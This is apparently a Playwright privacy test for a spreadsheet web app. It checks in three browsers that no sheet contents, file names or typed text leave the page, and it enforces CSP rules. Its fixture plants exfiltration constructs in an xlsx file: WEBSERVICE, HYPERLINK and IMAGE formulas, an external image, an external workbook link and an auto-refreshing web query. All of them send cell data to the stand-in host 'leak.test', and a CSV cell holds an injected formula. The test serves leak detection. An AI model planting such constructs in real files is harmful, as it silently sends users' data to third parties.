// 웹판이 시트 내용을 바깥으로 보내지 않는지 실제 브라우저(Chromium·Firefox·WebKit)로 확인한다 (npm run web:privacy).
//
// 빌드한 웹판(dist-web)을 가짜 주소 https://sheet.test 에 올린 것처럼 Playwright가 내주고(nginx.conf의 CSP 머리글 그대로),
// 브라우저가 내는 요청을 모두 기록한다. 바깥과 통하는 것을 일부러 넣은 시험 파일(WEBSERVICE·HYPERLINK·IMAGE 수식, 외부 통합 문서 링크,
// 인터넷 주소를 가리키는 그림·하이퍼링크·데이터 연결)과 CP949 CSV를 열고, 칸 고치기 → 수식 → 붙여넣기 → 정렬 → 저장(내려받기)까지 한 뒤:
//   - 요청은 같은 출처의 정적 GET과 애널리틱스 POST(본문이 정확히 { url: 출처+경로 })뿐이어야 하고
//   - 어떤 요청의 주소·머리글·본문에도 칸 내용·파일 이름·시트 이름·친 글·붙여 넣은 글이 없어야 하며
//   - 웹소켓·CSP 위반·바깥 주소 요청이 없어야 하고
//   - nginx.conf·빌드 meta CSP의 connect-src는 'self'(와 data:·blob:)와 애널리틱스 서버뿐이어야 한다.
// 실제 애널리틱스 서버에는 보내지 않는다 (가로채서 답한다).
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import assert from "node:assert/strict";
import { fileURLToPath } from "node:url";
import { strToU8, unzipSync, zipSync } from "fflate";
import { createBlankWorkbook } from "../desktop/xlsx/blank.js";
import { runCommand } from "../desktop/xlsx/commands.js";
import { openWorkbook, saveWorkbook } from "../desktop/xlsx/io.js";
import { encodeCsv } from "../desktop/xlsx/csv.js";

const root = fileURLToPath(new URL("../", import.meta.url));
const dist = path.join(root, "dist-web");
const BASE = (process.env.WEB_PRIVACY_BASE || "").replace(/\/+$/, "");
const ORIGIN = BASE || "https://sheet.test";
const ANALYTICS = "https://dev.wenivops.co.kr/api/weniv_analytics/collect/pageview";
const ANALYTICS_ORIGIN = new URL(ANALYTICS).origin;
const browsers = (process.env.PRIVACY_BROWSERS || "chromium,firefox,webkit").split(",").filter(Boolean);
if (!fs.existsSync(path.join(dist, "index.html"))) throw new Error("dist-web이 없어요. npm run web:build 먼저.");

// ── 바깥으로 새면 안 되는 표시 글 ──────────────────────────────────────
const SECRET = {
  cell: "PRIVACY-CELL-4F7Q",
  korean: "비밀값한글사과",
  sheet: "SECRET-SHEET-9P",
  file: "PRIVACY-FILE-8K2X",
  csvFile: "PRIVACY-CSV-3J9M",
  csvCell: "CSV-SECRET-5T8",
  typed: "TYPED-SECRET-6H1",
  pasted: "PASTED-SECRET-2W5",
  title: "DOCPROPS-SECRET-7C",
};
const LEAK_HOST = "leak.test";

// ── 시험 파일 ──────────────────────────────────────────────────────────
const temp = fs.mkdtempSync(path.join(os.tmpdir(), "wesheet-privacy-"));
const makeXlsx = () => {
  const wb = createBlankWorkbook({ sheetName: SECRET.sheet, title: SECRET.title });
  runCommand(wb, "write_values", {
    start: "A1",
    values: [
      ["이름", "값", "메모"],
      ["다", 30, SECRET.cell],
      ["가", 10, SECRET.korean],
      ["나", 20, `${SECRET.cell}-2`],
    ],
  });
  const bytes = saveWorkbook(wb, "xlsx");
  // 바깥과 통하는 것을 직접 넣는다 (AI·사람 입력으로는 막히는 것들이라 파일을 손으로 고친다)
  const files = unzipSync(bytes);
  const text = (name) => new TextDecoder().decode(files[name]);
  const put = (name, value) => {
    files[name] = strToU8(value);
  };
  let sheet = text("xl/worksheets/sheet1.xml");
  const formulas =
    `<row r="6"><c r="A6"><f>WEBSERVICE("http://${LEAK_HOST}/ws?q="&amp;C2)</f><v>0</v></c>` +
    `<c r="B6" t="str"><f>HYPERLINK("http://${LEAK_HOST}/h?"&amp;C2,"보기")</f><v>보기</v></c>` +
    `<c r="C6"><f>_xlfn.IMAGE("http://${LEAK_HOST}/i.png?"&amp;C2)</f><v>0</v></c>` +
    `<c r="D6"><f>[1]Sheet1!A1</f><v>7</v></c>` +
    `<c r="E6" t="str"><f>_xlfn.FILTERXML("&lt;a&gt;"&amp;C2&amp;"&lt;/a&gt;","//a")</f><v>x</v></c></row>`;
  sheet = sheet.replace("</sheetData>", `${formulas}</sheetData>`);
  sheet = sheet.replace(/<pageMargins/, `<hyperlinks><hyperlink ref="C2" r:id="rIdLink"/></hyperlinks><pageMargins`);
  sheet = sheet.replace("</worksheet>", '<drawing r:id="rIdDrawing"/></worksheet>');
  if (!/xmlns:r=/.test(sheet)) sheet = sheet.replace("<worksheet ", '<worksheet xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" ');
  put("xl/worksheets/sheet1.xml", sheet);
  put(
    "xl/worksheets/_rels/sheet1.xml.rels",
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
      `<Relationship Id="rIdLink" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="http://${LEAK_HOST}/link?${SECRET.cell}" TargetMode="External"/>` +
      '<Relationship Id="rIdDrawing" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/drawing" Target="../drawings/drawing1.xml"/></Relationships>'
  );
  put(
    "xl/drawings/drawing1.xml",
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><xdr:wsDr xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
      '<xdr:twoCellAnchor><xdr:from><xdr:col>4</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>1</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:from><xdr:to><xdr:col>6</xdr:col><xdr:colOff>0</xdr:colOff><xdr:row>5</xdr:row><xdr:rowOff>0</xdr:rowOff></xdr:to>' +
      '<xdr:pic><xdr:nvPicPr><xdr:cNvPr id="2" name="그림 1"/><xdr:cNvPicPr/></xdr:nvPicPr><xdr:blipFill><a:blip r:link="rIdImage"/><a:stretch><a:fillRect/></a:stretch></xdr:blipFill>' +
      '<xdr:spPr><a:xfrm><a:off x="0" y="0"/><a:ext cx="1000000" cy="1000000"/></a:xfrm><a:prstGeom prst="rect"><a:avLst/></a:prstGeom></xdr:spPr></xdr:pic><xdr:clientData/></xdr:twoCellAnchor></xdr:wsDr>'
  );
  put(
    "xl/drawings/_rels/drawing1.xml.rels",
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rIdImage" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://${LEAK_HOST}/picture.png?${SECRET.cell}" TargetMode="External"/></Relationships>`
  );
  put(
    "xl/externalLinks/externalLink1.xml",
    '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><externalBook r:id="rId1"><sheetNames><sheetName val="Sheet1"/></sheetNames><sheetDataSet><sheetData sheetId="0"><row r="1"><cell r="A1"><v>7</v></cell></row></sheetData></sheetDataSet></externalBook></externalLink>'
  );
  put(
    "xl/externalLinks/_rels/externalLink1.xml.rels",
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="http://${LEAK_HOST}/book.xlsx" TargetMode="External"/></Relationships>`
  );
  put(
    "xl/connections.xml",
    `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><connections xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><connection id="1" name="웹 쿼리" type="4" refreshedVersion="6" background="1" refreshOnLoad="1" saveData="1"><webPr sourceData="1" parsePre="1" consecutive="1" xl2000="1" url="http://${LEAK_HOST}/query"/></connection></connections>`
  );
  let rels = text("xl/_rels/workbook.xml.rels");
  rels = rels.replace(
    "</Relationships>",
    '<Relationship Id="rIdExt1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="externalLinks/externalLink1.xml"/>' +
      '<Relationship Id="rIdConn" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/connections" Target="connections.xml"/></Relationships>'
  );
  put("xl/_rels/workbook.xml.rels", rels);
  let book = text("xl/workbook.xml");
  book = book.replace("</sheets>", '</sheets><externalReferences><externalReference r:id="rIdExt1"/></externalReferences>');
  if (!/xmlns:r=/.test(book)) book = book.replace("<workbook ", '<workbook xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships" ');
  put("xl/workbook.xml", book);
  let types = text("[Content_Types].xml");
  types = types.replace(
    "</Types>",
    '<Override PartName="/xl/drawings/drawing1.xml" ContentType="application/vnd.openxmlformats-officedocument.drawing+xml"/>' +
      '<Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/>' +
      '<Override PartName="/xl/connections.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.connections+xml"/></Types>'
  );
  put("[Content_Types].xml", types);
  const out = zipSync(files);
  openWorkbook(out, "a.xlsx"); // 이 앱이 여는 파일인지
  return out;
};
const xlsxPath = path.join(temp, `${SECRET.file}.xlsx`);
fs.writeFileSync(xlsxPath, makeXlsx());
const csvPath = path.join(temp, `${SECRET.csvFile}.csv`);
fs.writeFileSync(csvPath, encodeCsv(`이름,값,메모\r\n다,3,${SECRET.csvCell}\r\n가,1,${SECRET.korean}\r\n나,2,"=HYPERLINK(""http://${LEAK_HOST}/c"")"\r\n`, "euc-kr"));

// ── 서버 흉내 (nginx.conf의 CSP 머리글) ─────────────────────────────────
const nginx = fs.readFileSync(path.join(root, "web/nginx.conf"), "utf8");
const nginxCsp = /set \$csp "([^"]+)"/.exec(nginx)?.[1];
assert.ok(nginxCsp, "nginx.conf에서 CSP를 찾지 못했어요");
const builtCsp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/
  .exec(fs.readFileSync(path.join(dist, "index.html"), "utf8"))?.[1]
  ?.replace(/&#39;|&#x27;/g, "'")
  .replace(/&quot;/g, '"')
  .replace(/&amp;/g, "&");
assert.ok(builtCsp, "빌드한 index.html에 CSP meta가 없어요");
const directive = (policy, name) => (policy.split(";").map((part) => part.trim().split(/\s+/)).find(([key]) => key === name) || []).slice(1);
for (const [label, policy] of [["nginx.conf", nginxCsp], ["빌드 meta", builtCsp]]) {
  const connect = directive(policy, "connect-src");
  assert.deepEqual(connect.filter((source) => !["'self'", "data:", "blob:", ANALYTICS_ORIGIN].includes(source)), [], `${label} connect-src: ${connect.join(" ")}`);
  for (const name of ["default-src", "script-src", "img-src", "font-src", "frame-src", "object-src", "base-uri"]) {
    const sources = directive(policy, name);
    assert.ok(!sources.some((source) => /^(https?:|\*|wss?:)/.test(source)), `${label} ${name}에 바깥 주소: ${sources.join(" ")}`);
  }
  assert.deepEqual(directive(policy, "form-action"), ["'none'"], `${label} form-action`);
}

const MIME = { ".html": "text/html; charset=utf-8", ".js": "text/javascript; charset=utf-8", ".css": "text/css; charset=utf-8", ".svg": "image/svg+xml", ".ttf": "font/ttf", ".txt": "text/plain; charset=utf-8", ".json": "application/json" };
const serveStatic = (url) => {
  let pathname = decodeURIComponent(new URL(url).pathname);
  if (pathname.endsWith("/")) pathname += "index.html";
  const file = path.join(dist, pathname);
  if (!file.startsWith(dist) || !fs.existsSync(file) || fs.statSync(file).isDirectory()) return { status: 404, body: "not found" };
  const headers = { "content-type": MIME[path.extname(file)] || "application/octet-stream", "content-security-policy": nginxCsp, "x-content-type-options": "nosniff", "referrer-policy": "same-origin" };
  return { status: 200, headers, body: fs.readFileSync(file) };
};

// ── 브라우저마다 ───────────────────────────────────────────────────────
const { chromium, firefox, webkit } = await import("playwright");
const engines = { chromium, firefox, webkit };
const secrets = Object.values(SECRET);
const findSecrets = (text) => secrets.filter((secret) => text.includes(secret) || text.includes(encodeURIComponent(secret)));
const report = [];
let failed = false;

for (const name of browsers) {
  const requests = [];
  const problems = [];
  const browser = await engines[name].launch({ headless: true });
  try {
    const context = await browser.newContext({ acceptDownloads: true, viewport: { width: 1400, height: 900 } });
    await context.addInitScript(() => {
      // 파일 접근 API 대신 <input type=file>·내려받기 길을 쓴다 (모든 브라우저에서 같게)
      window.showOpenFilePicker = undefined;
      window.showSaveFilePicker = undefined;
      window.__cspViolations = [];
      document.addEventListener("securitypolicyviolation", (event) => window.__cspViolations.push(`${event.violatedDirective} ${event.blockedURI}`));
    });
    await context.route("**/*", async (route) => {
      const request = route.request();
      const url = request.url();
      const entry = { method: request.method(), url, headers: await request.allHeaders(), body: request.postData() || "" };
      requests.push(entry);
      if (url.startsWith(`${ORIGIN}/`)) {
        if (request.method() !== "GET") return route.fulfill({ status: 405, body: "" });
        if (BASE) return route.continue();
        return route.fulfill(serveStatic(url));
      }
      if (url === ANALYTICS) {
        const cors = { "access-control-allow-origin": ORIGIN, "access-control-allow-headers": "Content-Type, Session-Id", "access-control-allow-methods": "POST", "content-type": "application/json" };
        if (request.method() === "OPTIONS") return route.fulfill({ status: 204, headers: cors, body: "" });
        return route.fulfill({ status: 200, headers: cors, body: JSON.stringify({ session_id: "privacy-test-session" }) });
      }
      return route.abort();
    });
    const page = await context.newPage();
    page.on("websocket", (socket) => problems.push(`웹소켓: ${socket.url()}`));
    page.on("pageerror", (error) => problems.push(`화면 오류: ${error.message}`));
    await page.goto(`${ORIGIN}/`);
    const frameOf = async () => {
      const handle = await page.waitForSelector("iframe.is-active", { timeout: 30000 });
      return handle.contentFrame();
    };
    let frame = await frameOf();
    await frame.waitForSelector(".start, .grid", { timeout: 30000 });

    /** 파일 열기 (탭 틀의 고르기 창 → <input type=file>) */
    const openFile = async (file, mark) => {
      const chooser = page.waitForEvent("filechooser");
      await frame.evaluate(() => void window.wsheet.openDialog());
      await (await chooser).setFiles(file);
      await page.waitForFunction((text) => [...document.querySelectorAll("iframe")].some((item) => item.contentDocument?.querySelector(".grid")?.innerText.includes(text)), mark, { timeout: 60000 });
      frame = await frameOf();
      await frame.waitForFunction(() => !!window.__sheetDoc);
    };
    /** 칸 하나를 고른다 (A1에서 화살표로) */
    const goTo = async (row, col) => {
      await frame.focus(".cell-editor");
      await page.keyboard.press("Control+Home");
      for (let i = 0; i < row; i += 1) await page.keyboard.press("ArrowDown");
      for (let i = 0; i < col; i += 1) await page.keyboard.press("ArrowRight");
    };
    const typeInto = async (row, col, text) => {
      await goTo(row, col);
      await page.keyboard.type(text);
      await page.keyboard.press("Enter");
    };
    const valueAt = (row, col) => frame.evaluate(([r, c]) => {
      const doc = window.__sheetDoc;
      const sheet = doc.wb.worksheets[0];
      const value = sheet.value(r, c);
      return value && typeof value === "object" ? value.code : value;
    }, [row, col]);
    const paste = async (row, col, text) => {
      await goTo(row, col);
      await frame.evaluate((value) => {
        const data = new DataTransfer();
        data.setData("text/plain", value);
        const event = new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true });
        // Firefox는 만든 이벤트의 clipboardData를 빈 것으로 바꾼다 (사람이 붙여 넣을 때는 브라우저가 채운다)
        if (event.clipboardData?.getData("text/plain") !== value) Object.defineProperty(event, "clipboardData", { value: data });
        document.querySelector(".cell-editor").dispatchEvent(event);
      }, text);
    };
    /** A2:C5를 골라 오름차순 정렬 (오른쪽 단추 메뉴) */
    const sortAscending = async () => {
      await goTo(1, 0);
      for (let i = 0; i < 3; i += 1) await page.keyboard.press("Shift+ArrowDown");
      for (let i = 0; i < 2; i += 1) await page.keyboard.press("Shift+ArrowRight");
      const box = await (await frame.$(".grid")).boundingBox();
      // 지금 고른 칸 위에서 오른쪽 단추
      const cellBox = await frame.evaluate(() => {
        const active = document.querySelector(".grid .sel-active");
        const rect = active?.getBoundingClientRect();
        return rect ? { x: rect.x + rect.width / 2, y: rect.y + rect.height / 2 } : null;
      });
      const frameBox = await (await page.$("iframe.is-active")).boundingBox();
      const point = cellBox ? { x: frameBox.x + cellBox.x, y: frameBox.y + cellBox.y } : { x: frameBox.x + box.x + 120, y: frameBox.y + box.y + 45 };
      await page.mouse.click(point.x, point.y, { button: "right" });
      await frame.click(".context-menu >> text=오름차순 정렬");
    };
    const saveAndDownload = async () => {
      const download = page.waitForEvent("download", { timeout: 60000 });
      await frame.focus(".cell-editor");
      await page.keyboard.press("Control+s");
      const file = await download;
      const target = path.join(temp, `${name}-${Date.now()}-${file.suggestedFilename()}`);
      await file.saveAs(target);
      return target;
    };

    // ① xlsx: 열기 → 칸 고치기 → 수식 → 붙여넣기 → 정렬 → 저장
    await openFile(xlsxPath, SECRET.cell);
    await typeInto(4, 0, "라");
    await typeInto(4, 1, "5");
    await typeInto(4, 2, SECRET.typed);
    await sortAscending();
    await typeInto(7, 0, "=SUM(B2:B5)");
    await paste(8, 0, `${SECRET.pasted}\t99\n붙임둘\t98`);
    if (process.env.PRIVACY_DEBUG) {
      console.log(name, await frame.evaluate(() => JSON.stringify(Array.from({ length: 11 }, (_, r) => [0, 1, 2].map((c) => window.__sheetDoc.wb.worksheets[0].value(r, c))))));
    }
    const savedXlsx = await saveAndDownload();
    const reopened = openWorkbook(new Uint8Array(fs.readFileSync(savedXlsx)), "a.xlsx").worksheets[0];
    const column = (col) => Array.from({ length: 10 }, (_, row) => reopened.value(row, col));
    assert.deepEqual(column(0).slice(0, 5), ["이름", "가", "나", "다", "라"], "정렬된 이름");
    assert.ok(column(2).includes(SECRET.typed), "친 글이 저장됐다");
    assert.ok(column(0).includes(SECRET.pasted), "붙여 넣은 글이 저장됐다");
    assert.equal(reopened.cell(7, 0)?.f, "SUM(B2:B5)");
    assert.equal(reopened.value(7, 0), 65);

    // ② CSV(CP949): 열기 → 고치기 → 저장
    await openFile(csvPath, SECRET.csvCell);
    await typeInto(4, 2, `${SECRET.typed}-csv`);
    const savedCsv = await saveAndDownload();
    const csvText = new TextDecoder("euc-kr").decode(fs.readFileSync(savedCsv));
    assert.ok(csvText.includes(`${SECRET.typed}-csv`) && csvText.includes(SECRET.csvCell), "CSV에 저장됐다");

    // 잠시 기다려 늦게 나가는 요청도 모은다
    await page.waitForTimeout(1500);
    for (const item of page.frames()) {
      const violations = await item.evaluate(() => window.__cspViolations || []).catch(() => []);
      for (const violation of violations) problems.push(`CSP 위반: ${violation}`);
    }
    await context.close();
  } catch (error) {
    problems.push(`시험 실패: ${error.stack || error.message}`);
  } finally {
    await browser.close();
  }

  // ── 판정 ──
  let analytics = 0;
  for (const entry of requests) {
    const all = `${entry.url}\n${JSON.stringify(entry.headers)}\n${entry.body}`;
    const leaked = findSecrets(decodeURIComponent(all.replace(/%(?![0-9A-Fa-f]{2})/g, "%25")));
    if (leaked.length) problems.push(`내용이 담긴 요청: ${entry.method} ${entry.url} (${leaked.join(", ")})`);
    if (entry.url.startsWith(`${ORIGIN}/`)) {
      if (entry.method !== "GET") problems.push(`같은 출처지만 GET이 아닌 요청: ${entry.method} ${entry.url}`);
      if (new URL(entry.url).search) problems.push(`쿼리가 붙은 요청: ${entry.url}`);
      if (entry.body) problems.push(`본문이 있는 요청: ${entry.url}`);
    } else if (entry.url === ANALYTICS && entry.method === "OPTIONS") {
      // CORS 사전 요청 (본문 없음)
      if (entry.body) problems.push("애널리틱스 사전 요청에 본문이 있어요");
    } else if (entry.url === ANALYTICS && entry.method === "POST") {
      analytics += 1;
      let body = null;
      try {
        body = JSON.parse(entry.body);
      } catch {
        body = entry.body;
      }
      if (JSON.stringify(body) !== JSON.stringify({ url: `${ORIGIN}/` })) problems.push(`애널리틱스 본문이 { url: 출처+경로 }가 아니에요: ${entry.body}`);
    } else problems.push(`바깥으로 나간 요청: ${entry.method} ${entry.url}`);
  }
  if (analytics > 1) problems.push(`애널리틱스를 ${analytics}번 보냈어요 (페이지를 열 때 한 번)`);
  const ok = problems.length === 0;
  failed ||= !ok;
  report.push({ name, ok, requests: requests.length, analytics, problems });
  console.log(`${ok ? "✓" : "✗"} ${name}: 요청 ${requests.length}개 (같은 출처 GET ${requests.filter((entry) => entry.url.startsWith(`${ORIGIN}/`)).length}, 애널리틱스 POST ${analytics})`);
  for (const problem of problems) console.log(`   ${problem}`);
}

fs.rmSync(temp, { recursive: true, force: true });
console.log(failed ? "웹판이 바깥으로 내용을 보낼 수 있어요." : `시트 내용·파일 이름은 어떤 요청에도 담기지 않았어요 (${report.map((item) => item.name).join("·")}).`);
process.exitCode = failed ? 1 : 0;
